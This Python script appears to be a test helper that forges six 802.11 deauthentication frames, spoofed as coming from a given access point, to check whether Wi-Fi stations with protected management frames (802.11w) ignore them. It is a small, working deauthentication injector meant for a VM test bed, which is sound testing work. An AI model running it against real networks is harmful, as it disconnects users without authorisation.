"""air_forge.py -- what someone without a network's keys can send its
stations, for test/air_board_test.sh: run inside a vm whose second radio
is a monitor on the air's channel, it sends a station three
deauthentications in its access point's name, unprotected, and three more
to every station (a broadcast, with no MMIE). A station with management
frames protected (802.11w) must ignore them all, asking its access point
by an SA Query whether it really meant it; one without leaves at the
first. Usage: air_forge.py IFACE STATION BSSID. Bounded: six frames, 0.2 s
apart. Prints `forged 6`."""
import socket
import sys
import time

iface = sys.argv[1]
station = bytes.fromhex(sys.argv[2].replace(":", ""))
bssid = bytes.fromhex(sys.argv[3].replace(":", ""))
# The least radiotap header: version 0, no fields.
RADIOTAP = bytes([0, 0, 8, 0, 0, 0, 0, 0])
sock = socket.socket(socket.AF_PACKET, socket.SOCK_RAW)
sock.bind((iface, 0))
sent = 0
for to in (station, b"\xff" * 6):
	for i in range(3):
		# Deauthentication, reason 7: a class 3 frame from a station not associated.
		frame = bytes([0xc0, 0, 0x3a, 0x01]) + to + bssid + bssid + bytes([(sent << 4) & 0xff, sent >> 4, 7, 0])
		sock.send(RADIOTAP + frame)
		sent += 1
		time.sleep(0.2)
print("forged %d" % sent)
